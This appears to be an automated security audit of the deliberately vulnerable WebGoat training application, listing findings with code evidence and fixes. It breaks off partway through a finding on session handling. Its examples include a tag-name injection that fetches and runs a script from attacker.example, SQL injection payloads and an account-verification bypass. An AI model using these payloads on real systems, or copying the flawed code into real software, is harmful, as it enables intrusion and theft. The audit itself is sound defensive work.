
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```yaml
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
                  if: always()
```
- **Explanation**: `pre-commit/action@v3.0.1` and `pre-commit-ci/lite-action@v1.2.0` are third-party actions referenced by mutable version tags (and `actions/checkout@v7` / `actions/setup-python@v7` likewise). Tags in the upstream repositories can be re-pointed at any commit by the upstream owner, or by an attacker who compromises the upstream account. Because these actions execute with the workflow's `GITHUB_TOKEN` and full repository contents, a malicious tag update results in arbitrary code execution in the CI context (token theft, cache poisoning, tampering with build artifacts). The workflow should pin every action to a full 40-character commit SHA (e.g. `pre-commit/action@<sha> # v3.0.1`). The `if: always()` on the lite-action additionally guarantees the untrusted action runs even when earlier steps fail, widening the exposure window.

### [LOW] Workflow grants implicit (write-capable) token permissions with no `permissions` block
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-732 (Incorrect Permission Assignment for Critical Resource)
- **Evidence**:
```yaml
jobs:
  pre-commit:
      name: Pre-commit check
      runs-on: ubuntu-latest
      steps:
```
- **Explanation**: No job or workflow level `permissions:` key is declared, so the `GITHUB_TOKEN` inherits the repository/organization default permission set, which is frequently `contents: write` (and other write scopes). Every step here executes code from the repository under test (`mvn verify`, pre-commit hooks, `pre-commit-ci/lite-action` which runs hooks over all files). Any hook or build script that is attacker-influenced (e.g. a malicious `.pre-commit-config.yaml` or `pom.xml` plugin in a pull request from a branch of the same repo, or a compromised dependency) can read the token from `${{ secrets.GITHUB_TOKEN }}` and use it to push commits, modify releases, or alter workflow files. Declaring `permissions: contents: read` at the workflow level (and per-job) removes this escalation path.

## .github/workflows/release.yml

### [HIGH] Script injection via unquoted tag name interpolated into `run:` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```yaml
      - name: "Set labels for ${{ github.ref }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
      - name: Build with Maven
        run: |
          mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` is the raw tag name and is substituted *textually* into the shell script before execution (GitHub Actions expression interpolation happens before the shell runs). Git ref names forbid spaces, `~ ^ : ? * [ \` and control characters, but they **do** permit shell metacharacters such as `$`, `(`, `)`, backticks, `;`, `&`, `|`, and quotes. Any account able to push a tag (e.g. a compromised maintainer token, a hijacked CI credential, or a collaborator account) can push a tag such as:

  `v1.0$(curl -s https://attacker.example/x|sh)`

  which is expanded by the shell inside the double-quoted `echo` on line 25, and `;`/`|`/`$()` on line 26 (unquoted assignment) also allow arbitrary command execution. The injected value is additionally persisted into `$GITHUB_ENV` and re-interpolated on line 30, giving a second injection point into the Maven invocation.

  The step runs in the `release` job, which holds `contents: write`, the `GITHUB_TOKEN`, and (later in the same job) Docker Hub credentials, so successful injection yields arbitrary code execution on the runner and exfiltration of the release token and registry secrets, plus the ability to publish tampered artifacts (`webgoat/webgoat:latest`) to Docker Hub. The tag name must be validated (e.g. matched against `^v[0-9.]+$` and passed through an environment variable rather than interpolated directly into the script) before use.

### [MEDIUM] Third-party actions pinned to mutable tags while given write tokens and registry credentials
- **File**: `.github/workflows/release.yml:113`
- **CWE**: CWE-829
- **Evidence**:
```yaml
      - name: Push the changes to new branch
        uses: devops-infra/action-commit-push@v1.5.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
...
      - name: "Create release"
        uses: softprops/action-gh-release@v3
...
      - name: "Build and push WebGoat"
        uses: docker/build-push-action@v7.3.0
        with:
          push: true
```
- **Explanation**: The workflow pulls in several third-party actions by floating tag (`@v3`, `@v4.7.0`, `@v7.3.0`, `@v1.5.0`, `@v1.4.0`) rather than by full commit SHA. Tags are mutable: whoever controls the upstream action repository can repoint `v1.5.0` at a new commit containing malicious code. Because these actions are executed with `secrets.GITHUB_TOKEN` (repository `contents: write` and `pull-requests: write`) and with Docker Hub credentials in the environment, a compromised or hijacked upstream action can steal the token, push arbitrary commits/releases to the repository, or publish backdoored `webgoat/webgoat:latest` images to Docker Hub — with no change to this repository's code. Pinning every action to a full commit SHA (and enabling Dependabot/Renovate for updates) removes this supply-chain path.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable XStream 1.4.5 allows remote code execution via XML deserialization
- **File**: `pom.xml:112` (version) / `pom.xml:333-336` (dependency declaration)
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
    <xstream.version>1.4.5</xstream.version>
...
    <dependency>
      <groupId>com.thoughtworks.xstream</groupId>
      <artifactId>xstream</artifactId>
    </dependency>
```
- **Explanation**: XStream 1.4.5 is affected by multiple published deserialization vulnerabilities (CVE-2021-21351, CVE-2021-39139, CVE-2021-39140, CVE-2021-39141, CVE-2021-39144, CVE-2021-39147, CVE-2021-39154, CVE-2021-39159). XStream's default type-permission model in 1.4.x allows instantiation of arbitrary gadget classes, so an attacker who can submit XML that is deserialized by XStream (e.g. through the deserialization lesson endpoints or any request body bound to an `XStream` instance) can craft a payload using known gadget chains (`java.beans.EventHandler`, `sun.rmi.server.UnicastRef`, `ProcessBuilder`-based chains, etc.) and achieve arbitrary code execution on the server. The library is shipped in the main (compile/runtime) classpath of the packaged application, so the vulnerable code path is reachable in the deployed artifact. The version must be upgraded to a currently supported release (1.4.20+ / 1.4.x with the security framework enabled, or the maintained `xstream` 1.4.21 line) and the type allow-list must be restricted.

### [MEDIUM] xml-resolver 1.2 is vulnerable to XXE / external entity resolution
- **File**: `pom.xml:111` (version) / `pom.xml:341-344` (dependency declaration)
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```
    <xml-resolver.version>1.2</xml-resolver.version>
...
    <dependency>
      <groupId>xml-resolver</groupId>
      <artifactId>xml-resolver</artifactId>
    </dependency>
```
- **Explanation**: xml-resolver versions before 1.3.0 (CVE-2022-23437) resolve external entities/catalog URIs without restriction. When the resolver is used to parse or resolve XML documents (directly, or indirectly through `DocumentBuilderFactory`/`SAXParser` configured with the resolver, or through XStream/JAXB parsing paths), an attacker-supplied XML document containing an external entity or a crafted catalog reference can force the server to fetch arbitrary `file://`, `http://` or internal-network resources. This yields local file disclosure and SSRF against internal services (e.g. cloud metadata endpoints), and can be chained with an XXE-based data exfiltration. Upgrade to xml-resolver 1.3.0+ and ensure the underlying parsers disable DTD/external entity processing.

### [MEDIUM] Vulnerable Apache Commons Collections 3.2.1 pinned in the build
- **File**: `pom.xml:71`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
    <commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: The build pins `commons-collections:commons-collections` to 3.2.1, which is affected by the well-known deserialization gadget chains CVE-2015-6420 and CVE-2015-7501 (`InvokerTransformer`/`ChainedTransformer` → `Runtime.exec`). Any module that consumes `${commons-collections.version}` places this artifact on the classpath, and any code path that deserializes attacker-controlled data with a permissive `ObjectInputStream` can be turned into remote command execution. The 3.x line is unmaintained and has no fix; the dependency should be removed or replaced with `commons-collections4` (current release) with the dangerous transformer classes removed.

### [LOW] Apache Commons Lang 3.14.0 allows unbounded recursion (DoS)
- **File**: `pom.xml:74`
- **CWE**: CWE-674 (Uncontrolled Recursion)
- **Evidence**:
```
    <commons-lang3.version>3.14.0</commons-lang3.version>
```
- **Explanation**: `commons-lang3` versions up to 3.17.0 are affected by CVE-2025-48924: `ClassUtils.getClass(...)` performs unbounded recursion when resolving class names, allowing a remote attacker who controls a class-name string (e.g. a form field or JSON property that is converted to a class) to trigger a `StackOverflowError` and terminate the worker thread / degrade service availability. Upgrade to commons-lang3 3.18.0 or later.

### [LOW] Test-harness server (wiremock-standalone) shipped in the production dependency set
- **File**: `pom.xml:433-436`
- **CWE**: CWE-1188 (Insecure Default Initialization of Resource) / CWE-1357 (Reliance on Insufficiently Trustworthy Component)
- **Evidence**:
```
    <dependency>
      <groupId>org.wiremock</groupId>
      <artifactId>wiremock-standalone</artifactId>
    </dependency>
```
- **Explanation**: `wiremock-standalone` is declared without `<scope>test</scope>`, so it is packaged into the runnable application artifact. The standalone JAR bundles its own shaded copies of Jetty, Jackson and other libraries, which are frequently out of date and known to carry CVEs, and it exposes an HTTP control/admin API (stub mapping, request log and file-serving endpoints) that must never be reachable in a deployed environment. It should be moved to `test` scope (or removed from the runtime distribution) so the vulnerable bundled server is not deployed with the application.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure Deserialization with Command Execution in `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class defines a custom `readObject` that executes an operating-system command as a side effect of deserialization. Any endpoint, message queue, session store, cache, or file that deserializes untrusted data into `VulnerableTaskHolder` (or a collection/array containing it) becomes a remote command-execution primitive: an attacker crafts a serialized payload whose `taskAction` field is `sleep 1`/`ping ...` and submits it, causing `Runtime.getRuntime().exec()` to run during deserialization, before any application-level validation of the object. The only guard is the "requestedExecutionTime within the last 10 minutes" check, which is trivially defeated by the attacker because `requestedExecutionTime` is itself part of the attacker-controlled serialized stream — the attacker simply sets it to `LocalDateTime.now()` (or any value within the ±10-minute window) in the crafted payload. There is no class allow-list/`ObjectInputFilter`, no HMAC/signature verification of the serialized bytes, and no `readResolve`/`readObjectNoData` hardening. Impact: arbitrary command execution in the context of the server process.

### [HIGH] OS Command Injection via Unsanitized `taskAction` Passed to `Runtime.exec`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:63`
- **CWE**: CWE-78
- **Evidence**:
```java
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
        BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
```
- **Explanation**: `taskAction` is attacker-supplied data from the serialized stream and is passed verbatim to `Runtime.getRuntime().exec(String)`. The `startsWith("sleep")/startsWith("ping")` prefix check and the 22-character length limit are not a security control: the remainder of the string is still parsed as command-line arguments, so an attacker can supply options and arguments to the invoked binary (e.g. `ping` with attacker-chosen hosts/flags, or `sleep` with a chosen duration) and can also abuse the argument vector of the launched program. The length cap additionally provides no protection because the payload size is fully under attacker control. Combined with the deserialization path above, this yields command execution with attacker-influenced arguments; a proper fix would remove `exec` entirely from `readObject` and use a strict allow-list of permitted actions with argument validation, executed outside the deserialization callback.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: `csrf().disable()` removes Spring Security's synchronizer-token check from the entire filter chain. Any state-changing endpoint reachable by an authenticated user (lesson submissions, profile/registration changes, and the privileged `/service/admin/**` endpoints) can be triggered cross-site by an attacker who lures a logged-in victim to a malicious page containing an auto-submitting form or XHR. Because the admin endpoints are only protected by an authority check and not by an anti-CSRF token, an attacker can perform administrative actions in the context of a logged-in administrator.

### [HIGH] Plaintext password comparison via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96`
- **CWE**: CWE-256
- **Evidence**:
```java
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are stored and compared as cleartext strings. Any compromise of the user store (SQL injection in the lesson/user persistence layer, a leaked backup, or a misconfigured actuator endpoint) immediately discloses every user's credentials in plaintext, which can then be reused against other systems where users share the same password. A bcrypt/argon2/scrypt `PasswordEncoder` should be used instead.

### [MEDIUM] All Spring Boot Actuator endpoints exposed to unauthenticated users
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-200
- **Evidence**:
```java
                      "/actuator/**")
                      .permitAll()
```
- **Explanation**: The permit-all matcher covers the entire actuator namespace, not just `/actuator/health`. Endpoints such as `/actuator/env`, `/actuator/configprops`, `/actuator/beans`, `/actuator/mappings`, `/actuator/heapdump` and `/actuator/loggers` are then reachable without authentication. These disclose environment variables and configuration properties (potentially DB credentials, OAuth client secrets, API keys), the full internal route map, and even a memory dump containing session tokens and cleartext passwords. If the actuator exposure is not restricted elsewhere in the configuration, this is a direct unauthenticated information disclosure.

### [MEDIUM] Security response headers disabled (clickjacking / missing hardening headers)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-1021
- **Evidence**:
```java
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes `X-Frame-Options`/`frame-ancestors` CSP, `X-Content-Type-Options: nosniff`, `Cache-Control` on protected responses, and HSTS. The application can therefore be framed by a malicious site, enabling clickjacking attacks against authenticated users (e.g. tricking a user into clicking an in-app administrative or lesson action), and MIME-sniffing or protocol-downgrade issues become possible.

### [MEDIUM] Unauthenticated write access to the mail delivery endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-284
- **Evidence**:
```java
                  .requestMatchers(HttpMethod.POST, "/mail")
                  .permitAll()
```
- **Explanation**: Any anonymous internet client can POST arbitrary messages to the mailbox endpoint without a session. If the endpoint accepts a recipient parameter, an attacker can deliver attacker-controlled content (phishing links, HTML/JS payloads) into any user's mailbox, which is then rendered by the authenticated `/mail` view — turning the app into a mail relay and a stored-XSS/phishing delivery vector against logged-in users. The endpoint should be authenticated and/or restricted to a service credential, and the sender/recipient should be validated server-side.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization: any user can delete every user's mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-284 (Improper Access Control) / CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The handler ignores the caller's identity entirely (no `Authentication` parameter, no `findByRecipient` scoping) and calls `mailboxRepository.deleteAll()`, which wipes the whole `Email` table — every recipient's mail, not just the caller's. Any authenticated user (and, depending on the Spring Security filter chain, potentially an unauthenticated request if `/mail/**` is only partially protected) can issue `DELETE /mail` and destroy all other users' mailboxes, including mail that lessons rely on (e.g. account-recovery/2FA flows). This is a denial-of-service / broken access control on a shared multi-tenant resource; the fix is to scope the delete to the authenticated principal, e.g. `mailboxRepository.deleteByRecipient(authentication.getName())`.

### [MEDIUM] Missing authorization and mass assignment on mail send allows recipient spoofing
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-284 (Improper Access Control) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The request body is bound directly to the `Email` entity and persisted, with no check on who is sending and no restriction on the `recipient` field. A caller can set `recipient` to another user's name (or `victim@...`) and inject arbitrary subject/body content into that user's mailbox, impersonating a legitimate sender (e.g. a "password reset" or "account verification" mail that the victim will trust), and can also set the `read` flag and other entity fields via mass assignment. The endpoint should derive the sender from the `Authentication` principal and validate/whitelist the recipient instead of trusting client-supplied values.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via username in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
  private void createLessonsForUser(WebGoatUser webGoatUser) {
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
    flywayLessons.apply(webGoatUser.getUsername()).migrate();
  }
```
- **Explanation**: The username is attacker-controlled (it is supplied by the user during registration via `addUser(username, password)`) and is concatenated directly into a SQL statement executed through `JdbcTemplate`. The double quotes around the identifier provide no protection: a username such as `x" ; DROP SCHEMA public CASCADE; --` terminates the quoted identifier and injects arbitrary SQL. Even without destructive statements, the attacker can inject additional statements (e.g. `x"; CREATE TABLE t(...); --`) or manipulate the schema creation. Because the statement runs with the application's DB privileges (and the schema is created `authorization dba`), this allows data destruction, data exfiltration, or privilege manipulation. The value must be bound as a parameter (e.g. `?` with `PreparedStatement`, or validated/whitelisted against a strict identifier pattern) instead of being concatenated.

### [MEDIUM] Password reset performs no ownership/administrator authorization check
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94`
- **CWE**: CWE-639
- **Evidence**:
```java
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The method resets the password of *any* account identified only by the supplied username and performs no check that the caller is that user or an administrator. Any endpoint or service that forwards a user-supplied `username`/`newPassword` pair to this method becomes an account-takeover primitive: an authenticated (or even unauthenticated, depending on the calling path) attacker supplies another victim's username and sets a password of their choosing, then logs in as the victim — including accounts with the `existing.getRole()` role that is preserved here. Authorization for this operation must be enforced in the service layer (compare the target username with the authenticated principal, or require an admin role).

### [LOW] User passwords stored in clear text (NoOp password encoding)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
```
- **Explanation**: The clear-text password is persisted verbatim (and the account is also created that way in `addUser`). If the user table is ever exposed through SQL injection (see the finding above), a backup leak, or a misconfigured endpoint, every credential is immediately usable without any cracking effort. Passwords should be stored with a slow, salted adaptive hash (bcrypt/scrypt/Argon2/PBKDF2) so that disclosure of the store does not yield usable credentials.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Account verification bypass — submitted security questions are never actually validated
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication) / CWE-863 (Incorrect Authorization)
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The method only rejects the request when a *known* question key (`secQuestion0`/`secQuestion1`) is present **and** its answer is wrong. The size check merely requires the submitted map to contain exactly 2 entries — it does not require those entries to be the expected keys. An attacker therefore posts two arbitrary keys with arbitrary values, e.g. `secQuestion2=anything&secQuestion3=anything`. `containsKey("secQuestion0")` and `containsKey("secQuestion1")` are both `false`, so both validation branches are skipped and the method falls through to `return true`, verifying the account without ever knowing a security answer. In addition, the `userId` parameter is completely ignored: all lookups are hardcoded to `verifyUserId` (1223445), so the verification result of one user's stored answers is applied to whatever user is being verified, and the answers of the target user are never consulted. The result is a full account-verification / authentication bypass allowing an attacker to take over an arbitrary account.

### [MEDIUM] Hardcoded security-question credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-259 (Use of Hard-coded Password)
- **Evidence**:
```java
  private static final Integer verifyUserId = 1223445;
  private static final Map<String, String> userSecQuestions = new HashMap<>();

  static {
    userSecQuestions.put("secQuestion0", "Dr. Watson");
    userSecQuestions.put("secQuestion1", "Baker Street");
  }
```
- **Explanation**: The security-question answers used as the authentication factor are embedded in the compiled artifact as plain string literals, together with the account identifier they belong to. Anyone with read access to the JAR/class files (or to the repository) can extract them and replay them against the verification endpoint to authenticate as user `1223445`, defeating the purpose of the knowledge-based factor. Secrets used for authentication should be stored in a secret manager or a salted password hash, never as literals in source.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string concatenation in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The SQL statement is built by concatenating raw request parameters into the query string. Using `PreparedStatement` here provides no protection because the values are embedded in the SQL text before the statement is prepared, so they are parsed as SQL syntax rather than bound as parameters. Although `username_login` is constrained to the literal `Larry` by the check on line 39, `password_login` is fully attacker-controlled and is concatenated into the `password` predicate. An attacker can submit a password such as:

```
' OR '1'='1
```

which produces the query:

```sql
select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'
```

The predicate becomes always-true, `resultSet.next()` returns a row, and the endpoint returns `success(this).feedback("challenge.solved").feedbackArgs(flags.getFlag(5))`, leaking the flag for challenge 5. More powerful payloads are also possible, e.g. `password_login = ' OR 1=1 UNION SELECT flag FROM flags --` (or a `UNION SELECT` against other tables/columns) to extract arbitrary database contents such as other users' credentials and flags from other challenges, and boolean/time-based blind techniques (`' AND SLEEP(5)--`) for further data exfiltration. The fix is to use genuine parameter binding, e.g. `connection.prepareStatement("select password from challenge_users where userid = ? and password = ?")` with `statement.setString(1, username_login)` and `statement.setString(2, password_login)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation uses weak/small public exponents (e = 3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-46`
- **CWE**: CWE-326 (Inadequate Encryption Strength) / CWE-310 (Cryptographic Issues)
- **Evidence**:
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };

  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
    keyPairGenerator.initialize(kpgSpec);
    // keyPairGenerator.initialize(2048);
    return keyPairGenerator.generateKeyPair();
  }
```
- **Explanation**: The public exponent is randomly chosen from a set that includes the Fermat primes 3, 5, 17 and 257. Small public exponents are cryptographically unsafe for RSA:
  - With `e = 3` (and to a lesser extent 5/17), the classic **Hastad broadcast attack** recovers the plaintext when the same message is RSA-encrypted to the same key under three different recipients, and **Coppersmith's short-pad attack** recovers blocks of plaintext when the message is padded with short/known prefixes.
  - Low-exponent RSA is also the precondition for **Bleichenbacher-style signature forgery** against permissive PKCS#1 v1.5 verification, and for cube-root/root attacks on raw (unpadded) RSA operations.
  - The randomness of the exponent selection means roughly 4/5 of generated key pairs are produced with an exponent that should never be used; the "secure" case (65537) is only reached by chance.
  - The commented-out `keyPairGenerator.initialize(2048)` shows the intended safe configuration (default exponent 65537) was deliberately replaced with this weak variant.
  
  The fix is to always use a large fixed public exponent (65537) — `keyPairGenerator.initialize(2048)` — and never to derive the exponent from a pool of small Fermat primes.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken MD5 hash algorithm for security-relevant hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```java
        MessageDigest md = MessageDigest.getInstance("MD5");
        md.update(secret.getBytes());
        byte[] digest = md.digest();
        md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken (practical collision and preimage attacks, and trivial brute-force/rainbow-table reversal of short low-entropy secrets). Any code or protocol that relies on MD5 output for integrity, password storage, or secret derivation can be attacked: an attacker who obtains the digest can recover the plaintext secret (here from a 5-element dictionary) essentially instantly. The digest is also published directly to the client via the `/crypto/hashing/md5` endpoint, so the only protection of the secret is the strength of MD5, which is negligible. A collision-resistant, salted construction (e.g. bcrypt/PBKDF2/Argon2 for passwords, SHA-256+HMAC for integrity) should be used instead.

### [LOW] Predictable pseudo-random generator used to select secret material
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
        String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator with a 48-bit seed that is derived from system time; it is not cryptographically secure and its output sequence is reproducible/predictable. Using it to pick secret material means the chosen secret (and therefore the published hash) can be guessed or reconstructed by an attacker who knows the approximate request time, and the same value may repeat across sessions. `SecureRandom` should be used for any security-relevant random selection.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure Java Deserialization of Untrusted User Input (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is attacker-controlled and is only Base64-decoded before being fed straight into a plain `java.io.ObjectInputStream` with no `ObjectInputFilter`, no `resolveClass()` override, and no allow-list of permitted classes. Java's native deserialization performs arbitrary class instantiation and invokes `readObject()`/`readResolve()` on any class present on the application classpath, so an attacker who supplies a crafted serialized payload (e.g. a Commons-Collections `InvokerTransformer`/`ChainedTransformer` chain, or any other gadget chain available in the dependency tree) can achieve arbitrary code execution in the server process — reading files, executing commands, or taking over the container. The subsequent `instanceof VulnerableTaskHolder` check happens *after* `readObject()` has already run, so it provides no protection; the gadget chain executes during deserialization itself. The `delay > 7000` / `delay < 3000` window and the `InvalidClassException` handling merely steer the attacker toward a payload that sleeps for 3–7 seconds (a classic time-based blind RCE oracle), they do not mitigate the flaw. Any request to `POST /InsecureDeserialization/task` with a malicious Base64 body triggers the exploit. Remediation: use a strict `ObjectInputFilter`/allow-list, or avoid native Java serialization entirely (e.g. JSON with explicit type binding), and never deserialize attacker-supplied data in an internet-facing endpoint.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable / brute-forceable session identifiers generated with `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-340 (Predictability of Session ID)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: The session identifier is composed of a monotonically increasing counter (`++id`) plus the current epoch millisecond, where the counter's starting value comes from `java.util.Random` seeded implicitly with `System.nanoTime()`. `java.util.Random` is a 48-bit LCG whose seed is derived from the clock, so an attacker who can approximate the application start time (trivially from HTTP `Date` headers or by observing the epoch-millisecond suffix of any issued ID) can recover the seed and compute the exact counter value. The remaining entropy is only the millisecond timestamp, which the attacker controls by timing their request. The result is a session ID space that is effectively enumerable: the attacker can iterate candidate IDs of the form `<counter>-<epochMillis>` (a few thousand guesses per millisecond window) and, once one is accepted, impersonate the victim. `SecureRandom` with at least 128 bits of entropy should be used instead.

### [HIGH] Authentication bypass / session hijacking — any known session ID is marked authenticated
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-287 (Improper Authentication) / CWE-294 (Authentication Bypass by Capture-replay)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
